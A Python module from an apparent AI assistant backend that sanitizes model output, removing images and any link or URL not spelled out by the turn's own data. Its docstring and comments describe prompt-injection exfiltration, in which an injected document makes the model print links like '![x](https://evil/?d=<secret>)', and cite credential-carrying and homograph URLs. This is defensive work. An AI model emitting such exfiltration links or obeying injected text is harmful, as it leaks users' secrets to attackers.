# src/palatium_ai/domain/policies/link_safety.py

"""A link or an image is content only when this turn's own data proves it (V2/D1).

An injected document can make the model print ``![x](https://evil/?d=<секрет>)`` or
``[клик](https://evil/?d=…)``. The client shown to the user never turns a Markdown
link into an ``<a>`` (``a`` renders as a span in both renderers), but the address is
still printed — and the same URL, written into prose, is one copy away from a
clickable surface. So the guard is on the server, at the boundary every renderer
passes through, and it is an allowlist, not a blocklist:

* **images are always removed** — a caption is content, a remote fetch is not;
* a URL survives only if the *turn itself* spelled it out: the user's words, an
  attachment fence body, a tool-result fence body, or the previous assistant
  answer. ``worker_summary`` is deliberately not a source: the worker mirrors the
  document, and mirroring is exactly how an injected URL would launder itself;
* comparison happens on a canonical form (scheme/host/port/path/query, IDN →
  punycode, percent-decoding, no fragment, no default port), so ``https://bank.com``
  and ``https://bank.com/`` are one address while a Cyrillic homograph is not;
* a URL carrying credentials (``https://bank.com@evil.com``) is denied by shape —
  the host is ``evil.com``, and no allowlist entry can make that honest;
* only ``http``, ``https`` and ``mailto`` exist; ``javascript:``, ``data:`` and
  ``file:`` are removed with nothing kept (they cannot be "proven" by text).

Code and formula blocks are verbatim: the user's code is not sanitized (055).

Two prose modes (V2/D1 rollout, ``FORMATTER_LINK_PROSE_MODE``):

* ``enforce`` — an unproven address leaves the prose (label kept, bare URL removed).
* ``observe`` — prose is left byte-identical, but every occurrence still yields its
  ``StripReason`` so the turn's metric shows what *would* have been removed. This is
  how the false-positive rate is measured on real answers before prose enforcement is
  switched on: a search/MCP answer legitimately quotes addresses the turn never
  typed, and that rate is unknown.

``observe`` never covers content that cannot be *proven* at all: images, a
disallowed scheme and a credential-carrying URL are removed in both modes. They can
never be allowlisted (``normalize_url`` rejects them before the lookup), so removing
them cannot cost a legitimate reference — only the plain "the turn did not spell this
out" verdict is deferred.
"""

from __future__ import annotations

import re

from collections.abc import Callable, Iterable, Mapping
from dataclasses import dataclass
from typing import TYPE_CHECKING, Any, Literal
from urllib.parse import SplitResult, unquote, urlsplit

from pydantic import TypeAdapter

from palatium_ai.domain.content import ContentBlock
from palatium_ai.domain.policies.internal_vocabulary import VERBATIM_BLOCK_TYPES
from palatium_ai.domain.policies.payload_prune import DROP_KEY, prune_payload

if TYPE_CHECKING:
    from palatium_ai.domain.content import ContentDocument

#: Why a URL left the answer. Closed set: a counter label, so no free text (040).
StripReason = Literal["not_in_allowlist", "scheme", "userinfo", "label_mismatch", "image"]

#: Whether an occurrence was really removed or only reported (``observe`` mode).
StripOutcome = Literal["stripped", "observed"]

#: Prose enforcement mode of one turn (``FORMATTER_LINK_PROSE_MODE``).
ProseMode = Literal["enforce", "observe"]

#: events that are removed in **both** modes: no turn text can ever prove them
#: (``normalize_url`` rejects these before the allowlist lookup), so stripping them
#: is never a false positive. Everything else — a plain unproven address — is what
#: ``observe`` defers while the false-positive rate is measured.
_ALWAYS_ENFORCED_REASONS: frozenset[StripReason] = frozenset({"image", "scheme", "userinfo"})

_ALLOWED_SCHEMES = frozenset({"http", "https", "mailto"})
_DEFAULT_PORTS: Mapping[str, int] = {"http": 80, "https": 443}
#: ``ContentBlock`` is an ``Annotated`` discriminated union — a valid runtime type
#: form that pyright's ``TypeForm`` (PEP 747) check does not model: TOOL_LIMITATION (017).
_BLOCK_ADAPTER: TypeAdapter[ContentBlock] = TypeAdapter(ContentBlock)  # pyright: ignore[reportArgumentType]

#: Fenced code and inline code spans are verbatim — URLs inside them are not links.
_CODE_SEGMENT_RE = re.compile(r"(?P<fence>```[\s\S]*?(?:```|$))|(?P<span>`[^`\n]*`)")

_IMAGE_INLINE_RE = re.compile(
    r"!\[(?P<alt>[^\]\n]*)\]\(\s*(?:<(?P<angle>[^>\n]*)>|(?P<dest>[^)\s]+))"
    r"(?:\s+(?:\"[^\"]*\"|'[^']*'|\([^)]*\)))?\s*\)"
)
_IMAGE_REF_RE = re.compile(r"!\[(?P<alt>[^\]\n]*)\]\[(?P<ref>[^\]\n]*)\]")
_HTML_IMG_RE = re.compile(r"<img\b[^>]*?/?>", re.IGNORECASE)
_HTML_ANCHOR_RE = re.compile(r"<a\b(?P<attrs>[^>]*)>(?P<body>[\s\S]*?)</a\s*>", re.IGNORECASE)
_HTML_ANCHOR_OPEN_RE = re.compile(r"<a\b[^>]*>", re.IGNORECASE)
_HTML_ANCHOR_CLOSE_RE = re.compile(r"</a\s*>", re.IGNORECASE)
_HREF_ATTR_RE = re.compile(r"""href\s*=\s*(?:"(?P<dq>[^"]*)"|'(?P<sq>[^']*)'|(?P<bare>[^\s>]+))""", re.IGNORECASE)
_AUTOLINK_RE = re.compile(r"<(?P<dest>(?:https?://|mailto:)[^\s<>]+)>", re.IGNORECASE)
_MD_LINK_RE = re.compile(
    r"(?<!!)\[(?P<label>[^\]\n]*)\]\(\s*(?:<(?P<angle>[^>\n]*)>|(?P<dest>[^)\s]+))"
    r"(?:\s+(?:\"[^\"]*\"|'[^']*'))?\s*\)"
)
_MD_REF_LINK_RE = re.compile(r"(?<!!)\[(?P<label>[^\]\n]*)\]\[(?P<ref>[^\]\n]*)\]")
_REF_DEF_RE = re.compile(r"^[ ]{0,3}\[(?P<ref>[^\]\n]+)\]:[ \t]*(?:<(?P<angle>[^>\n]*)>|(?P<dest>\S+))")
_BARE_URL_RE = re.compile(r"(?<![A-Za-z0-9_])(?P<dest>(?:https?://|mailto:)[^\s<>\"'`]+)", re.IGNORECASE)
_URL_LIKE_RE = re.compile(r"^(?:https?://|mailto:)", re.IGNORECASE)

_TRAILING_PUNCT = ".,;:!?…»«\"'"
_TRAILING_PAIRS: tuple[tuple[str, str], ...] = (("(", ")"), ("[", "]"), ("{", "}"))
_EMPTY_BULLET_RE = re.compile(r"^[ \t]*[-*•][ \t]*$")

_MAX_HELD_LINK_CHARS = 400
#: URL openers whose *own prefix* may be split across chunks, longest first. A frame
#: ending in ``htt`` is not a URL yet, but the next chunk makes it one: painting it
#: now would leave ``ps://…`` behind when the address is removed (V2/D1).
_URL_OPENERS: tuple[str, ...] = ("https://", "http://", "https:/", "http:/", "mailto:")
_URL_PREFIXES: tuple[str, ...] = tuple(
    sorted(
        {opener[:length] for opener in _URL_OPENERS for length in range(1, len(opener) + 1)},
        key=len,
        reverse=True,
    )
)
_WORD_CHAR_RE = re.compile(r"[A-Za-z0-9_]")
_MARKUP_TAIL_RE = re.compile(r"</?(?:a\b[^<>]*|img\b[^<>]*)$", re.IGNORECASE)


def strips_prose(prose_mode: ProseMode, reason: StripReason) -> bool:
    """Whether an occurrence with ``reason`` may leave the prose in this mode.

    ``observe`` only defers the plain "the turn did not spell this out" verdict; the
    three events that no turn text can ever prove stay enforced (see module docstring).
    """
    return prose_mode == "enforce" or reason in _ALWAYS_ENFORCED_REASONS


def strip_outcome(prose_mode: ProseMode, reason: StripReason) -> StripOutcome:
    """Counter label for one occurrence: really removed, or only reported."""
    return "stripped" if strips_prose(prose_mode, reason) else "observed"


def normalize_url(raw: str) -> tuple[str, StripReason | None]:
    """Canonical comparison key for a candidate address, or ``("", reason)``.

    The key is what the allowlist stores and what every check compares, so the same
    page written in two ways is one entry and a look-alike host is not. The query is
    part of the key: ``https://a.com/p`` and ``https://a.com/p?d=SECRET`` are two
    different addresses, and only the first one can be proven by a source text.
    """
    candidate = raw.strip().strip("<>").strip()
    if not candidate:
        return "", "not_in_allowlist"
    try:
        parsed = urlsplit(candidate)
        scheme = (parsed.scheme or "").lower()
        if scheme not in _ALLOWED_SCHEMES:
            return "", "scheme"
        if parsed.username is not None or parsed.password is not None:
            # ``https://bank.com@evil.com``: the click goes to evil.com. No source text
            # can prove such a shape, so it is denied by shape (V2 §4).
            return "", "userinfo"
        if scheme == "mailto":
            return _mailto_key(parsed)
        return _http_key(parsed, scheme)
    except ValueError:
        return "", "not_in_allowlist"


def _mailto_key(parsed: SplitResult) -> tuple[str, StripReason | None]:
    address = unquote(parsed.path).strip().lower()
    if "@" not in address:
        return "", "not_in_allowlist"
    return f"mailto:{address}", None


def _http_key(parsed: SplitResult, scheme: str) -> tuple[str, StripReason | None]:
    host = (parsed.hostname or "").strip().lower().rstrip(".")
    if not host:
        return "", "not_in_allowlist"
    if not host.isascii():
        # IDN homograph (``аpple.com`` with a Cyrillic ``а``) normalizes to its own
        # punycode label and therefore cannot equal the ASCII entry it imitates.
        try:
            host = host.encode("idna").decode("ascii").lower()
        except UnicodeError:
            return "", "not_in_allowlist"
    try:
        port = parsed.port
    except ValueError:
        return "", "not_in_allowlist"
    port_part = "" if port is None or port == _DEFAULT_PORTS.get(scheme) else f":{port}"
    path = _collapse_slashes(unquote(parsed.path)) or "/"
    query = unquote(parsed.query)
    key = f"{scheme}://{host}{port_part}{path}"
    if query:
        key += f"?{query}"
    return key, None


@dataclass(frozen=True, slots=True)
class StripEvent:
    """One occurrence the policy saw and what actually happened to it.

    ``outcome`` is per occurrence, not derived from ``reason`` at the metric site: a
    ``not_in_allowlist`` widget CTA is really removed even in ``observe`` mode, while a
    ``not_in_allowlist`` sentence is only reported. Deriving one from the other would
    make the measured ratio lie about what the user saw.
    """

    reason: StripReason
    outcome: StripOutcome


@dataclass(frozen=True, slots=True)
class TextSanitizeResult:
    """Sanitized text plus one entry per removed or observed URL (metric input)."""

    text: str
    events: tuple[StripEvent, ...] = ()

    @property
    def reasons(self) -> tuple[StripReason, ...]:
        """Events only, in occurrence order (preview/diagnostics convenience)."""
        return tuple(event.reason for event in self.events)


@dataclass(frozen=True, slots=True)
class LinkAllowlist:
    """Addresses this turn's own data spelled out, in canonical form."""

    keys: frozenset[str] = frozenset()

    @classmethod
    def from_sources(cls, *texts: str | None) -> LinkAllowlist:
        """Collect addresses from user words, fence bodies and the previous answer.

        ``worker_summary`` is not a caller of this method: the worker mirrors the
        document, so treating its prose as evidence would let an injected URL vouch
        for itself.
        """
        keys: set[str] = set()
        for text in texts:
            if not text:
                continue
            for candidate in _iter_candidates(text):
                key, reason = normalize_url(candidate)
                if key and reason is None:
                    keys.add(key)
        return cls(frozenset(keys))

    def allows(self, raw: str) -> bool:
        key, reason = normalize_url(raw)
        return bool(key) and reason is None and key in self.keys

    def __bool__(self) -> bool:
        """True when the turn proved at least one address."""
        return bool(self.keys)


class LinkSafetyPolicy:
    """One entry point for every path that writes user-visible text."""

    @classmethod
    def sanitize(
        cls,
        text: str,
        allowlist: LinkAllowlist,
        *,
        prose_mode: ProseMode = "enforce",
    ) -> TextSanitizeResult:
        """Strip images, gate links and bare URLs; leave code/fenced spans verbatim."""
        if not text:
            return TextSanitizeResult(text)
        events: list[StripEvent] = []
        out = _map_prose(text, lambda chunk: cls._sanitize_prose(chunk, allowlist, events, prose_mode))
        return TextSanitizeResult(out, tuple(events))

    @classmethod
    def sanitize_document(
        cls,
        document: ContentDocument,
        allowlist: LinkAllowlist,
        *,
        prose_mode: ProseMode = "enforce",
    ) -> tuple[ContentDocument, tuple[StripEvent, ...]]:
        """Gate every user-visible string of a document (code/formula exempt)."""
        payload = document.model_dump(mode="json")
        events: list[StripEvent] = []
        changed = cls._sanitize_node(payload, allowlist, events, prose_mode)
        if not changed:
            # ``observe`` changes nothing and must still report: the early return used
            # to drop every event, which would have made the measurement read zero.
            return document, tuple(events)
        pruned = prune_payload(payload)
        if not isinstance(pruned, dict):
            return document, tuple(events)
        return type(document).model_validate(pruned), tuple(events)

    @classmethod
    def sanitize_block(
        cls,
        block: ContentBlock,
        allowlist: LinkAllowlist,
        *,
        prose_mode: ProseMode = "enforce",
    ) -> tuple[ContentBlock | None, tuple[StripEvent, ...]]:
        """Gate one streamed block; ``None`` when nothing but a URL was in it."""
        payload = block.model_dump(mode="json")
        events: list[StripEvent] = []
        changed = cls._sanitize_node(payload, allowlist, events, prose_mode)
        if not changed:
            return block, tuple(events)
        pruned = prune_payload(payload)
        if not isinstance(pruned, dict):
            return None, tuple(events)
        return _BLOCK_ADAPTER.validate_python(pruned), tuple(events)

    @classmethod
    def hold_cut(cls, text: str) -> int:
        """Index up to which a preview may paint without splitting a link or a URL.

        A stream chunk boundary between ``[текст](htt`` and ``ps://…`` would paint the
        half the next frame can no longer remove, so the tail stays in the buffer —
        the same rule ``InternalVocabularyPolicy.safe_cut`` applies to our notation.
        """
        if not text:
            return 0
        # An unclosed fence means the tail *is* code: verbatim, not a link.
        if text.count("```") % 2 == 1:
            return len(text)
        return min(len(text), _bracket_cut(text), _url_cut(text), _markup_cut(text), _image_opener_cut(text))

    # ---- internals -----------------------------------------------------

    @classmethod
    def _sanitize_node(
        cls,
        node: object,
        allowlist: LinkAllowlist,
        events: list[StripEvent],
        prose_mode: ProseMode,
    ) -> bool:
        if isinstance(node, dict):
            if node.get("type") in VERBATIM_BLOCK_TYPES:
                return False
            return cls._sanitize_mapping(node, allowlist, events, prose_mode)
        if isinstance(node, list):
            return cls._sanitize_sequence(node, allowlist, events, prose_mode)
        return False

    @classmethod
    def _sanitize_mapping(
        cls,
        node: dict[str, Any],
        allowlist: LinkAllowlist,
        events: list[StripEvent],
        prose_mode: ProseMode,
    ) -> bool:
        changed = False
        emptied = False
        is_widget = node.get("type") == "widget"
        for key, value in node.items():
            if isinstance(value, str):
                clean = cls._sanitize_field(key, value, is_widget, allowlist, events, prose_mode)
                if clean == value:
                    continue
                node[key] = clean
                changed = True
                # ``None`` is a legal value for ``href``, not an emptied text field:
                # a stripped CTA leaves the block, a stripped sentence does not.
                emptied = emptied or _lost_content(value, clean)
            elif isinstance(value, list) and key == "source_refs" and _is_str_list(value):
                scrubbed = [_defang_reference(item, allowlist, events) for item in value]
                if scrubbed != value:
                    node[key] = scrubbed
                    changed = True
            elif isinstance(value, dict | list):
                changed = cls._sanitize_node(value, allowlist, events, prose_mode) or changed
        if emptied:
            node[DROP_KEY] = True
        return changed

    @classmethod
    def _sanitize_field(
        cls,
        key: str,
        value: str,
        is_widget: bool,
        allowlist: LinkAllowlist,
        events: list[StripEvent],
        prose_mode: ProseMode,
    ) -> str | None:
        """One string field: provenance label, widget CTA, or ordinary text."""
        if key == "source_ref":
            return _defang_reference(value, allowlist, events)
        if key == "href" and is_widget:
            return cls._gate_widget_href(value, allowlist, events)
        result = cls.sanitize(value, allowlist, prose_mode=prose_mode)
        events.extend(result.events)
        return result.text

    @classmethod
    def _sanitize_sequence(
        cls,
        node: list[Any],
        allowlist: LinkAllowlist,
        events: list[StripEvent],
        prose_mode: ProseMode,
    ) -> bool:
        changed = False
        for index, value in enumerate(node):
            if isinstance(value, str):
                result = cls.sanitize(value, allowlist, prose_mode=prose_mode)
                if result.text != value:
                    node[index] = result.text
                    changed = True
                events.extend(result.events)
            elif isinstance(value, dict | list):
                changed = cls._sanitize_node(value, allowlist, events, prose_mode) or changed
        return changed

    @classmethod
    def _gate_widget_href(
        cls,
        value: str,
        allowlist: LinkAllowlist,
        events: list[StripEvent],
    ) -> str | None:
        """A widget CTA is a real click target: keep it only if the turn proved it.

        ``WidgetBlock.href`` is optional in the contract, so the block survives with
        no button instead of the answer losing the reference it exists to show.
        """
        if not value.strip():
            return value
        if allowlist.allows(value):
            return value
        _key, reason = normalize_url(value)
        # The CTA is removed in every mode: a click target cannot be "observed".
        events.append(StripEvent(reason or "not_in_allowlist", "stripped"))
        return None

    @classmethod
    def _sanitize_prose(
        cls,
        chunk: str,
        allowlist: LinkAllowlist,
        events: list[StripEvent],
        prose_mode: ProseMode,
    ) -> str:
        # One address written as ``[x](https://a)`` is seen again by the bare-URL pass
        # in ``observe`` mode (the text is untouched), so occurrences are deduped by
        # (offset, destination): the counter must not report one link twice.
        seen: set[tuple[int, str]] = set()
        chunk = _strip_images(chunk, events)
        chunk = _strip_reference_definitions(chunk, allowlist, events, prose_mode, seen)
        chunk = _strip_html_links(chunk, allowlist, events, prose_mode, seen)
        chunk = _strip_autolinks(chunk, allowlist, events, prose_mode, seen)
        chunk = _strip_inline_links(chunk, allowlist, events, prose_mode, seen)
        if prose_mode == "enforce":
            # A reference marker is only a link while its definition survives, and the
            # definition may live in another chunk: observe mode leaves the marker too,
            # so the text it reports on is exactly the text the model wrote.
            chunk = _MD_REF_LINK_RE.sub(lambda match: match.group("label"), chunk)
        return _strip_bare_urls(chunk, allowlist, events, prose_mode, seen)


def _map_prose(text: str, transform: Callable[[str], str]) -> str:
    """Apply ``transform`` to prose only; fences and inline code stay byte-identical."""
    out: list[str] = []
    cursor = 0
    for match in _CODE_SEGMENT_RE.finditer(text):
        if match.start() > cursor:
            out.append(transform(text[cursor : match.start()]))
        out.append(match.group(0))
        cursor = match.end()
    if cursor < len(text):
        out.append(transform(text[cursor:]))
    return "".join(out)


def _strip_images(chunk: str, events: list[StripEvent]) -> str:
    """Images never survive: the caption is content, the fetch is not (V2 §1)."""

    def keep_alt(match: re.Match[str]) -> str:
        events.append(StripEvent("image", "stripped"))
        return match.group("alt")

    chunk = _IMAGE_INLINE_RE.sub(keep_alt, chunk)
    return _IMAGE_REF_RE.sub(keep_alt, chunk)


def _admits_strip(
    dest: str,
    offset: int,
    reason: StripReason,
    prose_mode: ProseMode,
    events: list[StripEvent],
    seen: set[tuple[int, str]],
) -> bool:
    """Record one occurrence once and answer «may the prose lose it in this mode?».

    ``(offset, destination)`` identifies the occurrence: in ``observe`` mode the text
    is untouched, so the later bare-URL pass finds the same address at the same offset
    and must not count it again. In ``enforce`` mode the earlier pass removed the bytes,
    so a shifted match has a different destination and is a genuinely new occurrence.
    """
    key = (offset, dest)
    if key not in seen:
        seen.add(key)
        events.append(StripEvent(reason, strip_outcome(prose_mode, reason)))
    return strips_prose(prose_mode, reason)


def _strip_reference_definitions(
    chunk: str,
    allowlist: LinkAllowlist,
    events: list[StripEvent],
    prose_mode: ProseMode,
    seen: set[tuple[int, str]],
) -> str:
    """``[1]: https://…`` is a link target, not a sentence: gate the whole line."""
    kept: list[str] = []
    line_start = 0
    for line in chunk.split("\n"):
        match = _REF_DEF_RE.match(line)
        if match is None:
            kept.append(line)
            line_start += len(line) + 1
            continue
        dest = match.group("angle") or match.group("dest") or ""
        dest_group = "dest" if match.group("dest") is not None else "angle"
        offset = line_start + match.start(dest_group)
        line_start += len(line) + 1
        if allowlist.allows(dest):
            kept.append(line)
            continue
        _key, reason = normalize_url(dest)
        if not _admits_strip(dest, offset, reason or "not_in_allowlist", prose_mode, events, seen):
            kept.append(line)
    return "\n".join(kept)


def _strip_html_links(
    chunk: str,
    allowlist: LinkAllowlist,
    events: list[StripEvent],
    prose_mode: ProseMode,
    seen: set[tuple[int, str]],
) -> str:
    """Raw HTML is never rendered by the client, but it is still text we must not ship."""
    chunk = _HTML_IMG_RE.sub(lambda _match: _record(events, "image"), chunk)

    def keep_body(match: re.Match[str]) -> str:
        body = match.group("body")
        href = _href_of(match.group("attrs"))
        if href is None:
            return body
        if allowlist.allows(href):
            return body
        _key, reason = normalize_url(href)
        href_offset = match.start("attrs") + match.group("attrs").find(href)
        if _admits_strip(href, href_offset, reason or "not_in_allowlist", prose_mode, events, seen):
            return body
        return match.group(0)  # observe: the tag stays exactly as written

    chunk = _HTML_ANCHOR_RE.sub(keep_body, chunk)
    if prose_mode != "enforce":
        return chunk
    chunk = _HTML_ANCHOR_OPEN_RE.sub("", chunk)
    return _HTML_ANCHOR_CLOSE_RE.sub("", chunk)


def _strip_autolinks(
    chunk: str,
    allowlist: LinkAllowlist,
    events: list[StripEvent],
    prose_mode: ProseMode,
    seen: set[tuple[int, str]],
) -> str:
    def keep(match: re.Match[str]) -> str:
        dest = match.group("dest")
        if allowlist.allows(dest):
            return match.group(0)
        _key, reason = normalize_url(dest)
        if not _admits_strip(dest, match.start("dest"), reason or "not_in_allowlist", prose_mode, events, seen):
            return match.group(0)
        return ""

    return _AUTOLINK_RE.sub(keep, chunk)


def _strip_inline_links(
    chunk: str,
    allowlist: LinkAllowlist,
    events: list[StripEvent],
    prose_mode: ProseMode,
    seen: set[tuple[int, str]],
) -> str:
    def keep(match: re.Match[str]) -> str:
        label = match.group("label")
        dest = match.group("angle") or match.group("dest") or ""
        if allowlist.allows(dest):
            return match.group(0)
        href_key, href_reason = normalize_url(dest)
        reason = href_reason or "not_in_allowlist"
        dest_offset = match.start("angle") if match.group("angle") else match.start("dest")
        label_is_url = _URL_LIKE_RE.match(label.strip()) is not None
        if label_is_url:
            label_key, _ = normalize_url(label)
            if label_key and href_key and label_key != href_key:
                # ``[https://bank.com](https://evil.com)``: the visible label lies
                # about the target, so neither address is trusted here.
                events.append(StripEvent("label_mismatch", strip_outcome(prose_mode, "label_mismatch")))
        if not _admits_strip(dest, dest_offset, reason, prose_mode, events, seen):
            return match.group(0)
        if label_is_url and not allowlist.allows(label):
            return ""
        return label

    return _MD_LINK_RE.sub(keep, chunk)


def _strip_bare_urls(
    chunk: str,
    allowlist: LinkAllowlist,
    events: list[StripEvent],
    prose_mode: ProseMode,
    seen: set[tuple[int, str]],
) -> str:
    def keep(match: re.Match[str]) -> str:
        raw = match.group("dest")
        address, tail = _split_trailing(raw)
        if allowlist.allows(address):
            return address + tail
        _key, reason = normalize_url(address)
        if not _admits_strip(address, match.start("dest"), reason or "not_in_allowlist", prose_mode, events, seen):
            return raw  # observe: address and the punctuation after it, untouched
        return tail.lstrip(" \t")

    return _BARE_URL_RE.sub(keep, chunk)


def _split_trailing(raw: str) -> tuple[str, str]:
    """Separate a bare URL from sentence punctuation that follows it."""
    end = len(raw)
    while end:
        char = raw[end - 1]
        if char in _TRAILING_PUNCT:
            end -= 1
            continue
        pair = next((pair for pair in _TRAILING_PAIRS if pair[1] == char), None)
        if pair is not None and raw[:end].count(pair[0]) < raw[:end].count(pair[1]):
            end -= 1
            continue
        break
    return raw[:end], raw[end:]


def _record(events: list[StripEvent], reason: StripReason) -> str:
    events.append(StripEvent(reason, "stripped"))
    return ""


def _href_of(attrs: str) -> str | None:
    match = _HREF_ATTR_RE.search(attrs)
    if match is None:
        return None
    return match.group("dq") or match.group("sq") or match.group("bare")


def _defang_reference(raw: str, allowlist: LinkAllowlist, events: list[StripEvent]) -> str:
    """A source label that is a URL survives as a label, never as a click target.

    ``source_ref`` is user-facing provenance (filename or URL). The citation panel
    turns any absolute http(s) reference into an ``<a>``, so a URL the turn did not
    spell out loses its scheme — the reader still sees where it came from, the
    client can no longer navigate there. ``quote``/``source_id`` are measured text
    and are never touched (I3).
    """
    if not _URL_LIKE_RE.match(raw.strip()):
        return raw
    if allowlist.allows(raw):
        return raw
    _, reason = normalize_url(raw)
    # A provenance label is a link surface in the citation panel: always defanged.
    events.append(StripEvent(reason or "not_in_allowlist", "stripped"))
    stripped = raw.strip()
    if stripped.lower().startswith("mailto:"):
        return stripped[len("mailto:") :]
    return stripped.split("://", 1)[1] if "://" in stripped else stripped


def _iter_candidates(text: str) -> Iterable[str]:
    """Addresses a *source* text may have spelled out (any syntax it may use)."""
    yield from _iter_markdown_targets(text)
    for match in _BARE_URL_RE.finditer(text):
        yield _split_trailing(match.group("dest"))[0]


def _iter_markdown_targets(text: str) -> Iterable[str]:
    """Targets of markdown/HTML link syntax (bare URLs are handled separately)."""
    for pattern in (_MD_LINK_RE, _IMAGE_INLINE_RE, _REF_DEF_RE):
        for match in pattern.finditer(text):
            target = match.group("angle") or match.group("dest")
            if target:
                yield target
    for match in _AUTOLINK_RE.finditer(text):
        yield match.group("dest")
    for match in _HREF_ATTR_RE.finditer(text):
        href = match.group("dq") or match.group("sq") or match.group("bare")
        if href:
            yield href


def _bracket_cut(text: str) -> int:
    """Hold a trailing, still-open ``[label](target`` / ``![alt](target``."""
    cut = len(text)
    for opener in ("![", "["):
        start = text.rfind(opener)
        if start < 0:
            continue
        fragment = text[start:]
        if len(fragment) > _MAX_HELD_LINK_CHARS or _closes_link(fragment):
            continue
        cut = min(cut, start)
    return cut


def _closes_link(fragment: str) -> bool:
    close = fragment.find("]")
    if close < 0:
        return False
    rest = fragment[close + 1 :]
    if not rest:
        # ``[label]`` alone is not a link yet: the next chunk may add ``(target)`` or
        # ``[ref]``. Painting it now leaves ``[label]()`` behind once the target is
        # stripped from a later frame.
        return False
    if rest.startswith("("):
        depth = 0
        for char in rest:
            if char == "(":
                depth += 1
            elif char == ")":
                depth -= 1
                if depth == 0:
                    return True
        return False
    if rest.startswith("["):
        return "]" in rest[1:]
    return True


def _url_cut(text: str) -> int:
    """Hold a trailing URL that may still be growing (or a partial scheme)."""
    for match in _BARE_URL_RE.finditer(text):
        raw = match.group("dest")
        _address, tail = _split_trailing(raw)
        if tail and not _purely_punctuation(tail):
            # A closing bracket already ended the URL: nothing can grow onto it.
            continue
        # ``https://evil.example/y.`` — the dot can belong to the address (``…/v1.2``),
        # so a URL that ends the buffer is still ambiguous and stays held. Painting its
        # tail first is how a split address leaked into the preview as ``.example/y``.
        if match.end() < len(text):
            continue
        start = match.start()
        if start > 0 and text[start - 1] == "<":
            start -= 1
        return start
    for prefix in _URL_PREFIXES:
        if not text.endswith(prefix):
            continue
        start = len(text) - len(prefix)
        if start == 0 or not _WORD_CHAR_RE.match(text[start - 1]):
            return start
    return len(text)


def _purely_punctuation(tail: str) -> bool:
    """True when every char is sentence punctuation (``.``, ``,``, ``;`` …), not a bracket."""
    return bool(tail) and all(char in _TRAILING_PUNCT for char in tail)


def _markup_cut(text: str) -> int:
    match = _MARKUP_TAIL_RE.search(text)
    return match.start() if match is not None else len(text)


def _image_opener_cut(text: str) -> int:
    """Hold a trailing ``!``: the next chunk may make it the ``![`` image opener.

    Without this, ``!`` is painted as prose and the following ``[alt](url)`` becomes a
    *link* on its own — the image guard then strips the target but leaves ``![alt]()``
    visible, which the document never shows.
    """
    return len(text) - 1 if text.endswith("!") else len(text)


def _collapse_slashes(path: str) -> str:
    return re.sub(r"/{2,}", "/", path)


def _is_str_list(value: list[Any]) -> bool:
    return all(isinstance(item, str) for item in value)


def _lost_content(before: str, after: str | None) -> bool:
    """True when a field that had words now has nothing to show."""
    if not isinstance(after, str) or not before.strip():
        return False
    stripped = after.strip()
    return not stripped or _EMPTY_BULLET_RE.match(stripped) is not None


__all__ = [
    "LinkAllowlist",
    "LinkSafetyPolicy",
    "ProseMode",
    "StripEvent",
    "StripOutcome",
    "StripReason",
    "TextSanitizeResult",
    "normalize_url",
    "strip_outcome",
    "strips_prose",
]
